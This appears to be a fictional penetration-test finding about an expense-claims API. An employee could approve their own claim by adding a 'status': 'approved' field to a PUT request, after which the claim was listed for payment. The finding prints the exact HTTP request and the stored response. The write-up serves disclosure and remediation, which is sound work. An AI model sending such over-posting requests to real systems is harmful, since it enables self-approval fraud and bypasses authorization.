---
finding: OAFS-0003
finding_revision: 1
fictional: true
groups:
  - name: Self-approval of expense claims
    risk: high
    rationale: >-
      An employee could approve their own claim, which the payment process then paid
      without further review.
    modifiers:
      - id: grants-privileges-or-money
    arrangement: workflow
    items:
      - type: http-endpoint
        values: {method: POST, path: /api/claims, role: Employee}
        notes: Creates a claim with the status "draft".
      - type: http-endpoint
        values: {method: PUT, path: "/api/claims/{id}", parameter: status, role: Employee}
        notes: Accepts the status "approved" from the employee who created the claim.
        control_fails: true
      - type: http-endpoint
        values: {method: GET, path: "/api/payments/pending", role: Finance}
        notes: Lists the claim as ready to pay.
---

## Technical Details

A user with the `Employee` role was able to change the `status` property of the `Claim` object through `PUT /api/claims/{id}`. The interface did not offer this change to the role.

The following request added the property:

```http
PUT /api/claims/8842 HTTP/1.1
Host: expenses.example.com
Content-Type: application/json

{"description": "Train ticket", "amount": 48.00, "status": "approved"}
```

A later request confirmed that the application stored the new value:

```http
GET /api/claims/8842 HTTP/1.1
Host: expenses.example.com

HTTP/1.1 200 OK
Content-Type: application/json

{"id": 8842, "description": "Train ticket", "amount": 48.00, "status": "approved"}
```

The claim then appeared in the list of payments ready for the finance team. The test claim was withdrawn before payment.
